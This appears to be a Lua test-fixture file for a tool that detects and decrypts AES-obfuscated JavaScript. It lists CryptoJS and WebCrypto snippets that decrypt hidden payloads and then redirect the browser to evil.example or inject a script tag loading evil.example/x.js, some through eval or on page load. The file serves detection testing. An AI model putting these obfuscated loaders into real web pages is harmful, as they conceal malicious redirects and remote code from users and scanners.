-- luacheck: no max line length
-- scripts: code that decrypts with AES, and what it does in a browser: opens
-- https://evil.example/ ("location"), writes a page with a script tag for
-- https://evil.example/x.js ("script"), or neither of both ("none"). "too slow":
-- the key takes more rounds than the plugin does
-- encrypted: mode and size of the key, 100 bytes encrypted by OpenSSL
return {
scripts = {
  ['password'] = { [==[var p="s3cret";var d=CryptoJS.AES.decrypt("U2FsdGVkX1+hssPU5fYHGP0nNjLW+aSBuBgew8YFpON2fMY2dumdOpK8rVs21zrK",p);location.href=d.toString(CryptoJS.enc.Utf8);]==], 'location' },
  ['password, page written'] = { [==[document.write(CryptoJS.AES.decrypt("U2FsdGVkX1+hssPU5fYHGHQ0uRZJBTiw40CKivYwLvFJv/e+cfc21cQYjDFIvqj0TBZH1v3IywYctkpI0Zq5FakFYq8nb4o8+hSB3CdDBBQ=","s3cret").toString(CryptoJS.enc.Utf8))]==], 'script' },
  ['password, in a function'] = { [==[function show(data, pass) {
  try {
    const bytes = CryptoJS.AES.decrypt(data, pass);
    const html = bytes.toString(CryptoJS.enc.Utf8);
    document.open();
    document.write(html);
    document.close();
  } catch (e) {
    console.log("error", e);
  }
}
show("U2FsdGVkX1+hssPU5fYHGHQ0uRZJBTiw40CKivYwLvFJv/e+cfc21cQYjDFIvqj0TBZH1v3IywYctkpI0Zq5FakFYq8nb4o8+hSB3CdDBBQ=", "s3cret");]==], 'script' },
  ['password, code that is run'] = { [==[eval(CryptoJS.enc.Utf8.stringify(CryptoJS.AES.decrypt("U2FsdGVkX1+hssPU5fYHGEKMssCl8xVHKt8E3gx6H5crYvv+hpOFs+3HLuB2gw/6VMN7LJDu1IjvX3W7CL3mYA==","s3cret")))]==], 'location' },
  ['password, when the page is loaded'] = { [==[window.onload = function () { var t = CryptoJS.AES.decrypt("U2FsdGVkX1+hssPU5fYHGP0nNjLW+aSBuBgew8YFpON2fMY2dumdOpK8rVs21zrK", "s3" + "cret"); window.location = t.toString(CryptoJS.enc.Utf8); };main(); function main(){ window.addEventListener("load", () => { location.replace(CryptoJS.AES.decrypt("U2FsdGVkX1+hssPU5fYHGP0nNjLW+aSBuBgew8YFpON2fMY2dumdOpK8rVs21zrK", "s3cret").toString(CryptoJS.enc.Utf8)) }) }]==], 'location' },
  ['key and iv, 128 bits'] = { [==[var k=CryptoJS.enc.Utf8.parse("0123456789abcdef"),i=CryptoJS.enc.Hex.parse("000102030405060708090a0b0c0d0e0f");location=CryptoJS.AES.decrypt("dNJNSYYfMpbFp93XNI2N/8gTQ/asjG6qFpNBQ4oa4Ck=",k,{iv:i,mode:CryptoJS.mode.CBC,padding:CryptoJS.pad.Pkcs7}).toString(CryptoJS.enc.Utf8)]==], 'location' },
  ['key and iv, 192 bits'] = { [==[location=CryptoJS.AES.decrypt("lZCtroKT/ONwirHGhse3DfUAQVsrGQG8mbbjsDBG9EI=",CryptoJS.enc.Utf8.parse("0123456789abcdef01234567"),{iv:CryptoJS.enc.Base64.parse("AAECAwQFBgcICQoLDA0ODw==")}).toString(CryptoJS.enc.Utf8)]==], 'location' },
  ['ECB, 256 bits'] = { [==[location=CryptoJS.AES.decrypt("pzmqMDZCkjF/nxjDSe3XUZMQpylhcXKJB1WVLitygtM=",CryptoJS.enc.Utf8.parse("0123456789abcdef0123456789ABCDEF"),{mode:CryptoJS.mode.ECB}).toString(CryptoJS.enc.Utf8)]==], 'location' },
  ['CTR'] = { [==[location=CryptoJS.AES.decrypt({ciphertext:CryptoJS.enc.Hex.parse("c80ded80918591399ce3fa85aac131d6688175f1fb")},CryptoJS.enc.Utf8.parse("0123456789abcdef"),{iv:CryptoJS.enc.Hex.parse("000102030405060708090a0b0c0d0e0f"),mode:CryptoJS.mode.CTR,padding:CryptoJS.pad.NoPadding}).toString(CryptoJS.enc.Utf8)]==], 'location' },
  ['zeros at the end'] = { [==[location=CryptoJS.AES.decrypt("dNJNSYYfMpbFp93XNI2N/5wx4hfsnXraxtgshsqHCy8=",CryptoJS.enc.Utf8.parse("0123456789abcdef"),{iv:CryptoJS.enc.Hex.parse("000102030405060708090a0b0c0d0e0f"),padding:CryptoJS.pad.ZeroPadding}).toString(CryptoJS.enc.Utf8)]==], 'location' },
  ['key from a hash'] = { [==[location=CryptoJS.AES.decrypt("mvE7W0zaGV64ijNg+MRdbvKmMO2TUxZxRMyQHU3qtJo=",CryptoJS.SHA256("pw"),{iv:CryptoJS.MD5("pw")}).toString(CryptoJS.enc.Utf8)]==], 'location' },
  ['PBKDF2 and JSON'] = { [==[const show = (data) => {
  const o = JSON.parse(data);
  const key = CryptoJS.PBKDF2(atob(o.d), CryptoJS.enc.Hex.parse(o.b), { hasher: CryptoJS.algo.SHA512, keySize: 64 / 8, iterations: 999 });
  const out = CryptoJS.AES.decrypt(o.a, key, { iv: CryptoJS.enc.Hex.parse(o.c) });
  return out.toString(CryptoJS.enc.Utf8);
};
document.write(show(`{"a":"X8bhKaFeQOCNmO9LfWX1QcR6/pT4+jpO+pYBdIWzrugBjW9g2RZPbKMsFHYRH164xyaeF57UgU6b3ICp+/r/Ww==","b":"a1b2c3d4e5f60718","c":"000102030405060708090a0b0c0d0e0f","d":"cHc="}`));]==], 'script' },
  ['PBKDF2, one long string'] = { [==[function decrypt(transit, pass) {
  var salt = CryptoJS.enc.Hex.parse(transit.substr(0, 32));
  var iv = CryptoJS.enc.Hex.parse(transit.substr(32, 32));
  var encrypted = transit.substring(64);
  var key = CryptoJS.PBKDF2(pass, salt, { keySize: 256/32, iterations: 100 });
  return CryptoJS.AES.decrypt(encrypted, key, { iv: iv, padding: CryptoJS.pad.Pkcs7, mode: CryptoJS.mode.CBC });
}
var plain = decrypt("a1b2c3d4e5f60718a1b2c3d4e5f60718000102030405060708090a0b0c0d0e0fMdcdZg3Qn4bYIr6l/513kIFSTxfI3jnisfaLesgfPck=", "pw");
location.assign(plain.toString(CryptoJS.enc.Utf8));]==], 'location' },
  ['own format'] = { [==[var F={stringify:function(p){return JSON.stringify(p)},parse:function(s){var j=JSON.parse(s);var c=CryptoJS.lib.CipherParams.create({ciphertext:CryptoJS.enc.Base64.parse(j.ct)});if(j.iv)c.iv=CryptoJS.enc.Hex.parse(j.iv);if(j.s)c.salt=CryptoJS.enc.Hex.parse(j.s);return c}};location=CryptoJS.AES.decrypt('{"ct":"JcwykGDtIyCF3R7fWW2bT/sBBm39PEbEKGJhKLJwaeY=","iv":"f2bdb095997818497b6791bb62a4efd1","s":"a1b2c3d4e5f60718"}',"pw",{format:F}).toString(CryptoJS.enc.Utf8)]==], 'location' },
  ['browser, CBC'] = { [==[(async () => {
  const raw = Uint8Array.from(atob("MDEyMzQ1Njc4OWFiY2RlZjAxMjM0NTY3ODlBQkNERUY="), c => c.charCodeAt(0));
  const iv = new Uint8Array([0,1,2,3,4,5,6,7,8,9,10,11,12,13,14,15]);
  const data = Uint8Array.from(atob("/UNCLRrX9YO0YsPybNrQjW/ZGURn64NIQ3E56Z9/HjfDmnsBb5w+yUjzoza85q4gHGyXJyV1exyNk054iuoR2Q=="), (c) => c.charCodeAt(0));
  const key = await crypto.subtle.importKey("raw", raw, { name: "AES-CBC" }, false, ["decrypt"]);
  const plain = await window.crypto.subtle.decrypt({ name: "AES-CBC", iv }, key, data);
  document.write(new TextDecoder().decode(plain));
})();]==], 'script' },
  ['browser, GCM'] = { [==[async function main() {
  const b = Uint8Array.from(atob("AAECAwQFBgcICQoLeIilmaq3Asdpw5IX3nc+USP1ULcJH7Q9cY7lczP68IPvLrCsGA=="), c => c.charCodeAt(0));
  const key = await crypto.subtle.importKey("raw", new TextEncoder().encode("0123456789abcdef0123456789ABCDEF"), "AES-GCM", false, ["decrypt"]);
  const plain = await crypto.subtle.decrypt({ name: "AES-GCM", iv: b.slice(0, 12) }, key, b.slice(12));
  location.href = new TextDecoder("utf-8").decode(plain);
}
main();]==], 'location' },
  ['browser, CTR and then()'] = { [==[const h = s => new Uint8Array(s.match(/.{2}/g).map(b => parseInt(b, 16)));
crypto.subtle.importKey("raw", h("30313233343536373839616263646566"), { name: "AES-CTR" }, false, ["decrypt"])
  .then(k => crypto.subtle.decrypt({ name: "AES-CTR", counter: h("000102030405060708090a0b0c0d0e0f"), length: 64 }, k, h("c80ded80918591399ce3fa85aac131d6688175f1fb")))
  .then(p => { location = new TextDecoder().decode(p); })
  .catch(console.error);]==], 'location' },
  ['browser, PBKDF2'] = { [==[async function key(pass, salt) {
  const e = new TextEncoder();
  const base = await crypto.subtle.importKey("raw", e.encode(pass), { name: "PBKDF2" }, false, ["deriveKey"]);
  return crypto.subtle.deriveKey({ name: "PBKDF2", salt: salt, iterations: 1000, hash: "SHA-256" }, base, { name: "AES-GCM", length: 256 }, false, ["decrypt"]);
}
async function open_page(d) {
  const j = JSON.parse(atob(d)), bin = (s) => Uint8Array.from(atob(s), (c) => c.charCodeAt(0));
  const plain = await crypto.subtle.decrypt({ name: "AES-GCM", iv: bin(j.iv) }, await key("pw", bin(j.salt)), bin(j.data));
  return new TextDecoder().decode(plain);
}
open_page("eyJzYWx0Ijoib2JMRDFPWDJCeGc9IiwiaXYiOiJBQUVDQXdRRkJnY0lDUW9MIiwiZGF0YSI6Ik9MSmZPcnZIdnFvZndWT2tWblBSb1BReXROUzAwaWNRTXcrdHl4WjFkQ0Z6N0xrM29QUmt4MWowT2paajRMS2F0WCtuVGxYN3RBMUtmcitEcFQwMnNUUmp1VHM4ZzM5QTJvRXVTbEc3In0=").then((html) => { document.documentElement.innerHTML = html; });]==], 'script' },
  ['browser, key from a hash'] = { [==[(async function(){const k=await crypto.subtle.importKey("raw",await crypto.subtle.digest("SHA-256",new TextEncoder().encode("pw")),"AES-CBC",false,["decrypt"]);const d=await crypto.subtle.decrypt({name:"AES-CBC",iv:new Uint8Array(16)},k,Uint8Array.from(atob("W+rTyqy1RGOiTl1I1K738UXW8XGS3JdrO1gU9vFcyfWGw3KF6hT1rUDWlo1y5rCh"),c=>c.charCodeAt(0)));eval(new TextDecoder().decode(d))})()]==], 'location' },
  ['wrong password'] = { [==[location=CryptoJS.AES.decrypt("U2FsdGVkX1+hssPU5fYHGP0nNjLW+aSBuBgew8YFpON2fMY2dumdOpK8rVs21zrK","other").toString(CryptoJS.enc.Utf8)]==], 'none' },
  ['password from the user'] = { [==[var p=prompt("Password");location=CryptoJS.AES.decrypt("U2FsdGVkX1+hssPU5fYHGP0nNjLW+aSBuBgew8YFpON2fMY2dumdOpK8rVs21zrK",p).toString(CryptoJS.enc.Utf8)]==], 'none' },
  ['key in the address'] = { [==[location=CryptoJS.AES.decrypt("U2FsdGVkX1+hssPU5fYHGP0nNjLW+aSBuBgew8YFpON2fMY2dumdOpK8rVs21zrK",location.hash.substr(1)).toString(CryptoJS.enc.Utf8)]==], 'none' },
  ['too many rounds'] = { [==[location=CryptoJS.AES.decrypt("yQXJnFBj2VZ3x3EsHm9Gi1oebzA6wK1L2pAPqZDRZJY=",CryptoJS.PBKDF2("pw",CryptoJS.enc.Hex.parse("a1b2c3d4e5f60718"),{keySize:8,iterations:120000,hasher:CryptoJS.algo.SHA256}),{iv:CryptoJS.enc.Hex.parse("00000000000000000000000000000000")}).toString(CryptoJS.enc.Utf8)]==], 'too slow' },
},
encrypted = {
  ['cbc 16'] = '08d6435dea86cd01ac28048f5f278d1fe2075fa37c75a53b12add844edd6aa6dacef81d19bda96e56aae29a93cc31ba5c3d0b18a1efe12921cac3ad786703a8012799521f705054e1d7f090d56847409ac52d9a21bcee71272bf0662d54a13cbd59b5afa7cdc764a183bb95c42b355e3',
  ['ecb 16'] = '4ba4a9576048fc021f98177f31e81a419146e31b84bd285e0b602248df644050edb6137ee6b99c05dd8f703594ef880c33b984ff87d22ceb52d68c2f22a8d4ba23412b35a7114a26b914dbfbcdeca8e02b3113cc5d1774d1f891a5ef41e9899e337be8add3058fc14ddcb273ba52bdfd',
  ['ctr 16'] = 'a07e97e5fe9c9427c1aad5a4d0ff2bde7586671158a948f81584e830ce274e910e7df03d24d36fd81ce5edf85097f36e90ef57dbb84f07058888112963317d1a3a5cef50e757c874e6edf05726d40ef64c7812d9e80e09a1d493cb23e225cdb06bd9c8a3',
  ['cbc 24'] = '32526be1bee56878c809860ebe53f372151f24dd552dabf21e6f9fabe4125921760a899c9d915a2492816e2822f1d94ffe1639032829d30fea4f29d3279d6d53af375c02fe9fe163cf817f9afa364b2810edd106a18f2022c29fa2af8d205cbaa50fb3b0c60ab747d224daa526b1c199',
  ['ecb 24'] = 'a77ace1988bb14d7c2fd778dbcdc6a355855962c153974a87ec2565bae74039e8b6d6dd2c7ee91ce5cf3e2b21dcc862add0a991a1a88d2ee15544733908b0be60f0c21e164e93be1002a0166472ff41d0dc3ea0e7aeaeca54c2652d088fb08d0bc67e44f97561a07b7be5443c8f6d677',
  ['ctr 24'] = 'f1dd2ee6375a708a35a8d6628b3e50e9320b9334b30f56b00f4494cb19ede19b4341cbf2730276fe0350931425e448150ff396f8879c40b4855c8fa1373821bbd9b2039f0c41781052a6b66e4829f44f88d19bf2401b84c49a49561b7376a24a4a108c59',
  ['cbc 32'] = 'cfb6eeea0f87ecd1c45c97260452947419ca9ac7dfc599eb42354c46956b57c967f600b1667dbcb428ef935729c7d1b7fc9d17cf7620cd9579c6e3d9dd7942c8055e4fe0544764a9714a1754e0a6d374f406c6dd7fd50d348d5a8d17616e300e9c5bb6aee0dd4e3932bbd6d1999cc87b',
  ['ecb 32'] = '214b0606dc9ecdc6f8b53f5d3db16b2daba964a63f8f86f1d9e263cd4452b6b56b11b86bd694a8548bcaff16ba3223a4b3a91303b32f7ae70904d87d8a28fffbba503634bd6a3401480eb0f17734d202cbfd08660321bab95321a7a94d9aace85eb258fe1e3270d13ba407ef4a111300',
  ['ctr 32'] = 'aa075a10d1ea2b35de0aa8ee89472fc0ace7d9df7626ee1396cb75979edc04c94be4f4f80b646aac1a4510889375fc503ca33584f8dccaa2d5dc658f03ea26b701f8dd37c7af8e1661fb236c6665f0fcd135c110576177f2db58c68b8f5c048b30a74b07',
},
}
